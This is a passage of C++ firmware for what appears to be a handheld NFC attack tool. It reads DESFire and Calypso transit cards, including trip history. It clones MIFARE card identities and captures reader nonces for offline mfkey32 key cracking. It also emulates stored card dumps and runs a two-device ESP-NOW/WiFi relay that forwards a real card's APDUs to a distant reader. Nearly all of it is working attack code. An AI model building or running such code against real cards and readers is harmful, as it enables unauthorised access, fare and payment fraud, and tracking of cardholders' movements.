              } else if (fs[0] == 3 || fs[0] == 4) {       // record linear/cyclic
                int rd = df_read_records(fids[f], 0, 1, fdata, sizeof(fdata));
                if (rd > 0) { int pos = snprintf(b, sizeof(b), "   rec=");
                  for (int k = 0; k < rd && k < 10; k++) pos += snprintf(b + pos, sizeof(b) - pos, "%02X", fdata[k]); lines.push_back(b); }
                else lines.push_back("   (rec denied)");
              }
            } else { snprintf(b, sizeof(b), "  f%02X (settings KO)", fids[f]); lines.push_back(b); }
          }
        }
      }
    }

    // Scrollable viewer (;=up .=down, BACK=menu)
    if (got && !lines.empty()) {
      int top = 0; const int lineH = 10, listY = 16; int vis = (H - listY - 14) / lineH; bool draw = true;
      while (true) {
        board().input->update(); Nav n = board().input->next();
        if (n == Nav::BACK) break;
        if (n == Nav::UP)   { if (top > 0) top--; draw = true; }
        if (n == Nav::DOWN) { if (top < (int)lines.size() - vis) top++; draw = true; }
        if (draw) { draw = false;
          d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "DESFire dump");
          d.setText(color::Green, color::Black, 1.0f);
          for (int i = 0; i < vis && top + i < (int)lines.size(); i++) d.text(2, listY + i * lineH, lines[top + i].c_str());
          d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, ";/. scroll  BACK=menu");
          d.flush();
        }
        delay(4);
      }
    }
    cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE;
  }

  // Calypso: activate -> RATS -> SELECT 1TIC.ICA -> READ RECORD environment (SFI 0x07).
  Tick modeCalypso(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (ctx.nav == Nav::BACK) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    // V1 parity (nfc_calypso_ui 'S'): save the FULL decoded report (Environment + all trips +
    // all contracts + extras) to SD, not just the summary line the on-screen scan auto-writes.
    // Re-runs the proven full-decode (shared with the serial `nfcb` path) on the card still held
    // to the reader, then the existing caly_write_report writer. Purely additive: the display
    // scan below is untouched, so a miss here cannot regress the Calypso view.
    if (ctx.key == 's' || ctx.key == 'S' || ctx.nav == Nav::DOWN) {   // DOWN = Nav alias for 'S' (save report); SELECT=rescan/BACK=menu are taken
      calypso::caly_isob_begin();
      calypso::CalypsoCard cc;
      bool ok = calypso::caly_decode_card(cc);
      if (ok) calypso::caly_write_report(cc);
      calypso::caly_isob_end();
      d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Calypso");
      d.setText(ok ? color::Green : color::Yellow, color::Black, 1.0f);
      d.text(6, 30, ok ? "Full report saved:" : "No card (hold on reader)");
      if (ok) { d.setText(color::White, color::Black, 1.0f); d.text(6, 44, "/evil/nfc/calypso/"); }
      d.setText(color::DarkGray, color::Black, 1.0f); d.text(6, H - 12, d.width() < 240 ? "S=sv ENT=rescan BACK" : "S=save  ENTER=rescan  BACK");
      d.flush();
      return Tick::CONTINUE;
    }
    if (subDone_ && ctx.nav != Nav::SELECT) return Tick::CONTINUE;
    subDone_ = true;
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Calypso");
    int y = 24; char l[48];
    // Calypso transit cards (Navigo, most FR transit) are ISO14443-B, not -A: do
    // REQB -> ATQB -> ATTRIB to reach ISO-DEP, then the same APDU flow. (V1 caly_dump.)
    calypso::caly_isob_begin();
    uint8_t pupi[4]; bool haveB = false;
    { uint8_t reqb[3] = {0x05, 0x00, 0x00}; int rl = 0;          // REQB: APf, AFI=all, 1 slot
      uint8_t* rx = transceive(reqb, 3, &rl, 60);
      if (rx && rl >= 5 && rx[0] == 0x50) { memcpy(pupi, rx + 1, 4); haveB = true; } }  // ATQB = 0x50|PUPI[4]|...
    if (!haveB) { d.setText(color::Yellow, color::Black, 1.0f); d.text(6, y, "No Calypso (ISO-B) tag"); calypso::caly_isob_end(); }
    else {
      uint8_t attrib[9] = {0x1D, pupi[0], pupi[1], pupi[2], pupi[3], 0x00, 0x08, 0x01, 0x00};  // FSDI=8 (low nibble), ISO14443-4
      int al = 0; transceive(attrib, 9, &al, 300);              // -> layer 4 (ISO-DEP)
      nfc_i_block_num = 0;
      uint8_t sel[14] = {0x00, 0xA4, 0x04, 0x00, 0x08, 0x31, 0x54, 0x49, 0x43, 0x2E, 0x49, 0x43, 0x41, 0x00};
      int sl; uint8_t* sr = apdu_xcv(sel, 14, &sl, 500);
      bool ok = sr && sl >= 2 && sr[sl - 2] == 0x90 && sr[sl - 1] == 0x00;
      if (!ok) { d.setText(color::Yellow, color::Black, 1.0f); d.text(6, y, "1TIC.ICA not present"); }
      else {
        d.setText(color::Green, color::Black, 1.0f); d.text(6, y, "Calypso 1TIC.ICA"); y += 13;
        uint8_t re[5] = {0x00, 0xB2, 0x01, (uint8_t)((0x07 << 3) | 4), 0x00}; int el; uint8_t* er = apdu_xcv(re, 5, &el, 500);
        d.setText(color::White, color::Black, 1.0f);
        if (er && el > 2) {
          // Deep decode: Environment -> network name + version + validity end.
          uint32_t nid = 0, vEnd = 0; uint8_t ver = 0;
          caly_parse_env(er, el - 2, &nid, &ver, &vEnd);
          snprintf(l, sizeof l, "%06lX %s", (unsigned long)nid, caly_network(nid));
          d.setText(color::Cyan, color::Black, 1.0f); d.text(6, y, l); y += 11;
          String dump = String("ENV v") + ver + " net " + String((unsigned long)nid, HEX);
          if (vEnd) { int Y, M, D; caly_days_to_date(vEnd, &Y, &M, &D);
            snprintf(l, sizeof l, "v%u  valid->%04d-%02d-%02d", ver, Y, M, D); }
          else snprintf(l, sizeof l, "version %u", ver);
          d.setText(color::White, color::Black, 1.0f); d.text(6, y, l); y += 11;
          // Events SFI 0x08 (trips): decode the latest, count the rest.
          int nEvt = 0; String lastTrip;
          for (int rec = 1; rec <= 3; rec++) {
            uint8_t rq[5] = {0x00, 0xB2, (uint8_t)rec, (uint8_t)((0x08 << 3) | 4), 0x00};
            int rl2; uint8_t* rr2 = apdu_xcv(rq, 5, &rl2, 400);
            if (!(rr2 && rl2 > 2 && rr2[rl2 - 2] == 0x90)) break;
            nEvt++;
            uint32_t day; uint16_t mn; uint8_t ec;
            if (rec == 1 && caly_decode_trip(rr2, rl2 - 2, &day, &mn, &ec)) {
              int Y, M, D; caly_days_to_date(day, &Y, &M, &D);
              char tb[48]; snprintf(tb, sizeof tb, "%04d-%02d-%02d %02d:%02d %s", Y, M, D, mn / 60, mn % 60, caly_transport(ec >> 4));
              lastTrip = tb; }
          }
          int nCtr = 0;
          for (int rec = 1; rec <= 4; rec++) {
            uint8_t rq[5] = {0x00, 0xB2, (uint8_t)rec, (uint8_t)((0x09 << 3) | 4), 0x00};
            int rl2; uint8_t* rr2 = apdu_xcv(rq, 5, &rl2, 400);
            if (rr2 && rl2 > 2 && rr2[rl2 - 2] == 0x90) nCtr++; else break;
          }
          if (lastTrip.length()) { d.setText(color::Green, color::Black, 1.0f); d.text(6, y, ("Last: " + lastTrip).c_str()); y += 11; }
          char cs[48]; snprintf(cs, sizeof cs, "Trips:%d  Contracts:%d", nEvt, nCtr);
          d.setText(color::Cyan, color::Black, 1.0f); d.text(6, y, cs);
          storage().writeText("/evil/nfc/calypso.txt", (dump + " | " + caly_network(nid) + " | last " + lastTrip).c_str());
        } else { d.text(6, y, "ENV read empty"); }
      }
      calypso::caly_isob_end();   // restore NFC-A reader state
    }
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(6, H - 12, d.width() < 240 ? "S=sv ENT=rescan BACK" : "S=save  ENTER=rescan  BACK");
    d.flush();
    return Tick::CONTINUE;
  }

  // mfkey (MIFARE): present a cloned card identity in ST25R3916 target mode, answer
  // the reader's AUTH with a fixed tag nonce, and capture the reader's encrypted
  // {nr,ar}. The {uid,block,keytype,nt,nr,ar} tuples go to SD for offline mfkey32.
  // Ported from V1 nfc_mfemul_ui (ino:51941). Capture mode needs no secret key.
  // Blocking loop (same pattern as MIFARE read-all): BACK via the hardware input.
  Tick modeMfkey(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (ctx.nav == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }

    // V1 (ino:51933-51964): if /evil/mfemul.bin exists, FULL-emulate that identity directly
    // (no card needed) - serve reader READ/WRITE from the dump. Otherwise fall through to the
    // nonce-capture clone flow below. V2 had dropped the full-emulation entry point.
    if (mfe_load_dump_bin("/evil/mfemul.bin")) {
      uint8_t uid[4]; memcpy(uid, g_mfe_dump.uid, 4);
      mfe_begin(uid, 4, g_mfe_dump.atqa, g_mfe_dump.sak);
      unsigned long lastDraw = 0; bool run = true;
      while (run) {
        int ev = mfe_service_once(&g_mfe_dump, /*capture_only=*/false);
        if (ev != MFE_EV_IDLE || millis() - lastDraw > 250) {
          lastDraw = millis();
          d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
          d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "mfkey FULL EMUL");
          char l[48]; snprintf(l, sizeof l, "UID %02X%02X%02X%02X", uid[0], uid[1], uid[2], uid[3]);
          d.setText(color::Green, color::Black, 1.0f); d.text(4, 22, l);
          d.setText(color::White, color::Black, 1.0f); d.text(4, 36, "/evil/mfemul.bin loaded");
          d.setText(color::Cyan, color::Black, 1.0f); d.text(4, 54, "Emulating to a reader...");
          d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
        }
        board().input->update();
        if (board().input->next() == Nav::BACK) run = false;
      }
      mfe_end(); cmd(NFC_CMD_STOP_ALL);
      nfcv_restore_isoa();
      state_ = MENU; dirty_ = true;
      return Tick::CONTINUE;
    }

    // Step 1: clone a presented card's identity (blocking; BACK cancels).
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "mfkey (MIFARE)");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(14, 46, "Place card to CLONE...");
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=cancel"); d.flush();
    CardInfo c = {};
    while (!c.valid) {
      board().input->update();
      if (board().input->next() == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      c = activate();
      if (!c.valid) delay(150);
    }
    // Seed g_mfe_dump.uid (used for cuid) with the first 4 UID bytes.
    memcpy(g_mfe_dump.uid, c.uid, 4);
    g_mfe_dump.sak = c.sak; g_mfe_dump.atqa = c.atqa; g_mfe_dump.loaded = false;
    mfe_begin(c.uid, c.uid_len, c.atqa, c.sak);

    // Step 2: capture loop. Persist each new nonce as it is seen.
    int saved = 0; unsigned long lastDraw = 0;
    bool run = true;
    while (run) {
      int ev = mfe_service_once(NULL, /*capture_only=*/true);
      while (saved < g_mfe_ncount) {
        MfeNonce& e = g_mfe_nonces[saved];
        char line[96];
        snprintf(line, sizeof line, "cuid=%08X blk=%d key=%c nt=%08X nr=%08X ar=%08X",
                 e.uid, e.block, (e.keytype == 0x60 ? 'A' : 'B'), e.nt, e.nr, e.ar);
        // Release the field before touching the shared-SPI SD, then re-arm.
        cmd(NFC_CMD_STOP_ALL);
        storage().appendLine("/evil/nfc/mfkey_nonces.txt", line);
        emul_start(c.uid, c.uid_len, c.atqa, c.sak);
        saved++;
      }
      if (ev != MFE_EV_IDLE || millis() - lastDraw > 250) {
        lastDraw = millis();
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "mfkey (MIFARE)");
        String u = "UID "; char bb[4]; for (int i = 0; i < c.uid_len; i++) { snprintf(bb, sizeof bb, "%02X", c.uid[i]); u += bb; }
        d.setText(color::Green, color::Black, 1.0f); d.text(4, 20, u.c_str());
        char l[48]; snprintf(l, sizeof l, "ATQA %04X SAK %02X", c.atqa, c.sak);
        d.setText(color::White, color::Black, 1.0f); d.text(4, 32, l);
        snprintf(l, sizeof l, "Nonces captured: %d", g_mfe_ncount);
        d.setText(color::Cyan, color::Black, 1.0f); d.text(4, 50, l);
        if (g_mfe_ncount > 0) {
          MfeNonce& e = g_mfe_nonces[g_mfe_ncount - 1];
          d.setText(color::Yellow, color::Black, 1.0f);
          snprintf(l, sizeof l, "blk %d key%c", e.block, (e.keytype == 0x60 ? 'A' : 'B')); d.text(4, 66, l);
          snprintf(l, sizeof l, "nr %08X", e.nr); d.text(4, 80, l);
          snprintf(l, sizeof l, "ar %08X", e.ar); d.text(4, 94, l);
        } else {
          d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, 70, "Present to a reader...");
        }
        d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop ->SD"); d.flush();
      }
      board().input->update();
      if (board().input->next() == Nav::BACK) run = false;
    }
    mfe_end(); cmd(NFC_CMD_STOP_ALL);
    nfcv_restore_isoa();              // back to reader mode (field on) for later menu items
    state_ = MENU; dirty_ = true;
    return Tick::CONTINUE;
  }

  // Relay/Emul: role picker, mirroring how V1 exposes the relay sub-menu (ino:54606
  // "Emul capture / Relay: Reader (A) / Relay: Emul (B) / VirtCard (A)"). Roles 1-3
  // are the jalon-3 ESP-NOW A<->B APDU relay:
  //   0 Emul capture  : standalone ISO-DEP tag (no radio) — validates emul TX path.
  //   1 Reader (A)     : reads the real card, tunnels its APDUs to B over ESP-NOW.
  //   2 Emul (B)       : emulates the card to an external reader, tunnels to A.
  //   3 VirtCard (A)   : synthetic card (vcard profile table), no HAT/card needed.
  // Each role is a blocking loop (same pattern as modeMfkey); BACK via hardware input.
  Tick modeRelay(Context& ctx) {
    using namespace nfc_hat;
    if (ctx.nav == Nav::BACK) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    // V1 first asks for the relay LINK (APK WiFi phone vs Dual Cardputer/ESP-NOW),
    // ino:54435. APK picks the TCP transport (relayEmulApk); Dual drops into the
    // 4-role ESP-NOW picker below.
    int link = relayLinkMenu(ctx);
    if (link < 0) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }     // BACK from link picker
    if (link == 0) return relayEmulApk(ctx);                                   // APK (WiFi phone)
    int role = relayRoleMenu(ctx);
    if (role < 0) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }     // BACK from role picker
    if (role == 0) return relayEmulCapture(ctx);
    if (role == 1) return relayReaderA(ctx);
    if (role == 2) return relayEmulB(ctx);
    return relayVirtCardA(ctx);
  }

  // Blocking relay-link picker: 0 = APK (WiFi phone), 1 = Dual (2 Cardputer/ESP-NOW),
  // or -1 on BACK. V1 "Relay - liaison" menu (ino:54436).
  int relayLinkMenu(Context& ctx) {
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    static const char* items[2] = { "APK (WiFi phone)", "Dual (2 Cardputer)" };
    int sel = 0; bool draw = true;
    while (true) {
      if (draw) {
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay - liaison");
        for (int i = 0; i < 2; i++) {
          d.setText(i == sel ? color::Green : color::White, color::Black, 1.0f);
          String row = (i == sel ? "> " : "  "); row += items[i];
          d.text(10, 28 + i * 18, row.c_str());
        }
        d.setText(0x5AEB, color::Black, 1.0f);
        d.text(6, 74, d.width() < 240 ? "APK: phone rd (WiFi)" : "APK: phone reads card (WiFi)");
        d.text(6, 88, "Dual: 2nd Cardputer+HAT");
        d.text(4, H - 12, ";/. ENT BACK"); d.flush();
        draw = false;
      }
      board().input->update();
      Nav n = board().input->next();
      if (n == Nav::BACK) return -1;
      if (n == Nav::UP)   { sel = (sel + 1) % 2; draw = true; }
      if (n == Nav::DOWN) { sel = (sel + 1) % 2; draw = true; }
      if (n == Nav::SELECT) return sel;
      delay(10);
    }
  }

  // Blocking role picker. Returns 0..3, or -1 on BACK. V1 ino:54609.
  int relayRoleMenu(Context& ctx) {
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    static const char* items[4] = { "Emul capture", "Relay: Reader (A)", "Relay: Emul (B)", "VirtCard (A)" };
    int sel = 0; bool draw = true;
    while (true) {
      if (draw) {
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "NFC Relay/Emul");
        for (int i = 0; i < 4; i++) {
          d.setText(i == sel ? color::Green : color::White, color::Black, 1.0f);
          String row = (i == sel ? "> " : "  "); row += items[i];
          d.text(10, 24 + i * 16, row.c_str());
        }
        d.setText(0x5AEB, color::Black, 1.0f); d.text(4, H - 12, ";/. ENT BACK"); d.flush();
        draw = false;
      }
      board().input->update();
      Nav n = board().input->next();
      if (n == Nav::BACK) return -1;
      if (n == Nav::UP)   { sel = (sel + 3) % 4; draw = true; }
      if (n == Nav::DOWN) { sel = (sel + 1) % 4; draw = true; }
      if (n == Nav::SELECT) return sel;
      delay(10);
    }
  }

  // Role 0: standalone emulation capture (jalon 1, no radio). Present a cloned
  // ISO-DEP tag — RATS -> ATS, I-block -> SW 90 00, S(DESELECT) echoed. V1 ino:54632.
  Tick relayEmulCapture(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Emul capture");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(14, 46, "Place card to CLONE...");
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=cancel"); d.flush();
    CardInfo c = {};
    while (!c.valid) {
      board().input->update();
      if (board().input->next() == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      c = activate();
      if (!c.valid) delay(150);
    }
    emul_start(c.uid, c.uid_len, c.atqa, c.sak);
    uint8_t ats_use[64]; int ats_use_len = nfc_build_emul_ats(ats_use);
    uint8_t frame[320]; unsigned long lastDraw = 0;
    int cmds = 0, rats = 0, iblk = 0; uint8_t lastPcb = 0;
    bool run = true;
    while (run) {
      uint8_t irq = 0;
      int n = emul_poll(frame, sizeof frame, 100, &irq);
      if (n > 0) {
        uint8_t pcb = frame[0]; lastPcb = pcb; cmds++;
        if (pcb == 0xE0) {                              // RATS -> ATS
          g_reader_fsd = fsd_from_fsdi(n >= 2 ? (frame[1] >> 4) : 8);
          emul_tx(ats_use, ats_use_len); rats++;
        } else if ((pcb & 0xE2) == 0x02) {              // I-block -> SW 90 00
          uint8_t o[8]; int oi = 0;
          o[oi++] = 0x02 | (pcb & 0x01) | (pcb & 0x08);
          if (pcb & 0x08) o[oi++] = frame[1];
          o[oi++] = 0x90; o[oi++] = 0x00;
          emul_tx(o, oi); iblk++;
        } else if (pcb == 0xC2) {                        // S(DESELECT)
          uint8_t dd = 0xC2; emul_tx(&dd, 1);
        } else if (pcb == 0x50) {                        // HALT -> re-arm for the next tap
          emul_start(c.uid, c.uid_len, c.atqa, c.sak);
        }
      }
      if (n > 0 || millis() - lastDraw > 300) {
        lastDraw = millis();
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Emul capture");
        String u = "UID "; char bb[4]; for (int i = 0; i < c.uid_len && i < 10; i++) { snprintf(bb, sizeof bb, "%02X", c.uid[i]); u += bb; }
        d.setText(color::Green, color::Black, 1.0f); d.text(4, 20, u.c_str());
        char l[48]; snprintf(l, sizeof l, "ATQA %04X SAK %02X", c.atqa, c.sak);
        d.setText(color::White, color::Black, 1.0f); d.text(4, 32, l);
        snprintf(l, sizeof l, "Reader cmds: %d", cmds);
        d.setText(color::Cyan, color::Black, 1.0f); d.text(4, 50, l);
        snprintf(l, sizeof l, "RATS %d  I-blk %d", rats, iblk);
        d.setText(color::Yellow, color::Black, 1.0f); d.text(4, 64, l);
        if (cmds > 0) { snprintf(l, sizeof l, "last PCB %02X", lastPcb); d.setText(color::White, color::Black, 1.0f); d.text(4, 78, l); }
        else          { d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, 78, "Present to a reader..."); }
        d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
      }
      board().input->update();
      if (board().input->next() == Nav::BACK) run = false;
    }
    emul_stop(); cmd(NFC_CMD_STOP_ALL);
    nfcv_restore_isoa();              // back to reader mode (field on) for later menu items
    state_ = MENU; dirty_ = true;
    return Tick::CONTINUE;
  }

  // Role 1: Relay Reader unit A — reads the real card and tunnels its APDUs to B
  // over ESP-NOW. V1 ino:54683. Sends IDENT (UID/ATQA/SAK/ATS) until the first
  // request arrives, then forwards each RLY_T_REQ to the card via apdu_xcv and
  // ships the RLY_T_RESP back; a mute card re-activates + re-RATS + retries so one
  // session serves several taps.
  Tick relayReaderA(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay Reader (A)");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(14, 46, "Place card on reader...");
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=cancel"); d.flush();
    nfcv_restore_isoa();              // ensure reader field mode (NFC-A initiator, field on)
    CardInfo c = {};
    while (!c.valid) {
      board().input->update();
      if (board().input->next() == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      c = activate();
      if (!c.valid) delay(150);
    }
    // RATS for ISO-DEP cards; strip the 2-byte CRC the FIFO keeps (else ATS len mismatches B).
    uint8_t ats[64]; int ats_len = 0;
    if (c.sak & 0x20) {
      int rl; uint8_t rats[2] = {0xE0, 0x80};   // FSDI=8 -> FSD=256: avoids card->A chaining
      uint8_t* r = transceive(rats, 2, &rl, 200);
      if (r && rl > 2 && rl <= 66) { memcpy(ats, r, rl - 2); ats_len = rl - 2; }
    }
    nfc_i_block_num = 0;              // fresh ISO-DEP block numbering for this session (A<->card)
    if (!rly_begin()) { relayNoRadio(ctx); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    uint8_t ident[80]; int ii = 0;
    ident[ii++] = c.uid_len; memcpy(ident + ii, c.uid, c.uid_len); ii += c.uid_len;
    ident[ii++] = c.atqa & 0xFF; ident[ii++] = (c.atqa >> 8) & 0xFF; ident[ii++] = c.sak;
    ident[ii++] = ats_len; memcpy(ident + ii, ats, ats_len); ii += ats_len;
    unsigned long last_ident = 0; int served = 0; bool run = true; int dServed = -1;  // -1 forces the first paint
    while (run) {
      // Broadcast IDENT only until the transaction starts (served==0): re-flooding
      // the 80B IDENT once APDUs circulate would pollute the ESP-NOW channel.
      if (served == 0 && millis() - last_ident > 400) { rly_send(RLY_T_IDENT, 0, ident, ii); last_ident = millis(); }
      if (rly_req_ready) {
        uint8_t sq = rly_req_seq; int rq_len = rly_req_len; uint8_t rq[600];
        memcpy(rq, rly_req, rq_len); rly_req_ready = false;
        int rl; uint8_t* rr = apdu_xcv(rq, rq_len, &rl, 400);
        if (!rr || rl <= 0) {                           // mute card -> likely a new tap: re-activate + re-RATS + retry
          CardInfo c2 = activate();
          if (c2.valid) {
            if (c2.sak & 0x20) { int xl; uint8_t rt[2] = {0xE0, 0x80}; transceive(rt, 2, &xl, 200); }
            nfc_i_block_num = 0;
            rr = apdu_xcv(rq, rq_len, &rl, 400);
          }
        }
        if (rr && rl > 0) rly_send(RLY_T_RESP, sq, rr, rl);
        else { uint8_t sw[2] = {0x6F, 0x00}; rly_send(RLY_T_RESP, sq, sw, 2); }
        served++;
      }
      if (served != dServed) { dServed = served;   // repaint only when a new APDU is relayed -> no idle flicker
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay Reader (A)");
        String u = "Card UID: "; char bb[4]; for (int i = 0; i < c.uid_len && i < 10; i++) { snprintf(bb, sizeof bb, "%02X", c.uid[i]); u += bb; }
        d.setText(color::Green, color::Black, 1.0f); d.text(4, 22, u.c_str());
        char l[48]; snprintf(l, sizeof l, "SAK %02X  ATS %db", c.sak, ats_len);
        d.setText(color::White, color::Black, 1.0f); d.text(4, 38, l);
        d.text(4, 54, "Tunnel: ESP-NOW ch1");
        snprintf(l, sizeof l, "APDUs relayed: %d", served);
        d.setText(color::Cyan, color::Black, 1.0f); d.text(4, 70, l);
        d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
      }
      board().input->update();
      if (board().input->next() == Nav::BACK) run = false;
      delay(1);
    }
    rly_end();
    cmd(NFC_CMD_STOP_ALL); nfcv_restore_isoa();
    state_ = MENU; dirty_ = true;
    return Tick::CONTINUE;
  }

  // Role 2: Relay Emulator unit B — emulates the card to an external reader and
  // tunnels its I-block APDUs to A over ESP-NOW. V1 ino:54774. Waits for A's IDENT,
  // arms the passive target with the cloned identity, answers RATS with the FWI=14
  // ATS, re-arms on S(DESELECT) / identity change, and relays each I-block.
  Tick relayEmulB(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (!rly_begin()) { relayNoRadio(ctx); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
    d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay Emul (B)");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(10, 46, "Waiting Reader unit A...");
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=cancel"); d.flush();
    bool cancelled = false;
    while (!rly_ident_ready) {
      board().input->update();
      if (board().input->next() == Nav::BACK) { cancelled = true; break; }
      delay(20);
    }
    if (!cancelled) {
      emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak);
      rlog_begin();
      uint8_t ats_use[64]; int ats_use_len = nfc_build_emul_ats(ats_use);
      uint8_t cur_uid[10]; uint8_t cur_ulen = rly_uid_len; memcpy(cur_uid, rly_uid, rly_uid_len);
      uint8_t frame[320]; uint8_t seq = 0; int relayed = 0, wtx_sent = 0; uint8_t tgt_irq = 0;
      bool run = true, redraw = true;   // repaint only on change -> no idle flicker (unbuffered panel)
      int dRelayed = -1, dWtx = -1; uint8_t dIrq = 0xFF; unsigned long dRtt = ~0UL;
      while (run) {
        // re-arm if A switched to another card profile (identity changed)
        if (rly_ident_ready && (rly_uid_len != cur_ulen || memcmp(rly_uid, cur_uid, rly_uid_len) != 0)) {
          cur_ulen = rly_uid_len; memcpy(cur_uid, rly_uid, rly_uid_len);
          emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak);
          ats_use_len = nfc_build_emul_ats(ats_use); redraw = true;   // new UID -> force one repaint
        }
        uint8_t irq = 0; int n = emul_poll(frame, sizeof frame, 100, &irq); tgt_irq |= irq;
        if (n > 0) {
          uint8_t pcb = frame[0];
          if (pcb == 0xE0) {                            // RATS -> ATS
            g_reader_fsd = fsd_from_fsdi(n >= 2 ? (frame[1] >> 4) : 8);
            emul_tx(ats_use, ats_use_len);
          } else if (pcb == 0xC2) {                     // S(DESELECT) -> re-arm for the next tap
            uint8_t dd = 0xC2; emul_tx(&dd, 1);
            seq = 0; emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak);
          } else if ((pcb & 0xE2) == 0x02) {            // I-block: chaining + relay + response-chaining
            relay_service_iblock(frame, n, &seq, &relayed, &wtx_sent);
          }
        }
        if (redraw || relayed != dRelayed || wtx_sent != dWtx || tgt_irq != dIrq || g_last_rtt != dRtt) {
          redraw = false; dRelayed = relayed; dWtx = wtx_sent; dIrq = tgt_irq; dRtt = g_last_rtt;
          d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
          d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Relay Emul (B)");
          String u = "Emul UID: "; char bb[4]; for (int i = 0; i < rly_uid_len && i < 10; i++) { snprintf(bb, sizeof bb, "%02X", rly_uid[i]); u += bb; }
          d.setText(color::Green, color::Black, 1.0f); d.text(4, 20, u.c_str());
          char l[48]; snprintf(l, sizeof l, "SAK %02X ATS %db", rly_sak, ats_use_len);
          d.setText(color::White, color::Black, 1.0f); d.text(4, 34, l);
          snprintf(l, sizeof l, "Field: %s", (tgt_irq & 0x80) ? "ON " : ((tgt_irq & 0x40) ? "off" : "-")); d.text(4, 48, l);
          snprintf(l, sizeof l, "Relayed:%d WTX:%d", relayed, wtx_sent);
          d.setText(color::Yellow, color::Black, 1.0f); d.text(4, 62, l);
          snprintf(l, sizeof l, "RTT %lu/%lums max", g_last_rtt, g_max_rtt);
          d.setText(color::Cyan, color::Black, 1.0f); d.text(4, 76, l);
          d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
        }
        board().input->update();
        if (board().input->next() == Nav::BACK) run = false;
      }
      emul_stop();
      rlog_flush_sd();
    }
    rly_end();
    cmd(NFC_CMD_STOP_ALL); nfcv_restore_isoa();
    state_ = MENU; dirty_ = true;
    return Tick::CONTINUE;
  }

  // Role 3: VirtCard unit A (no HAT / no card) — synthetic card from the vcard
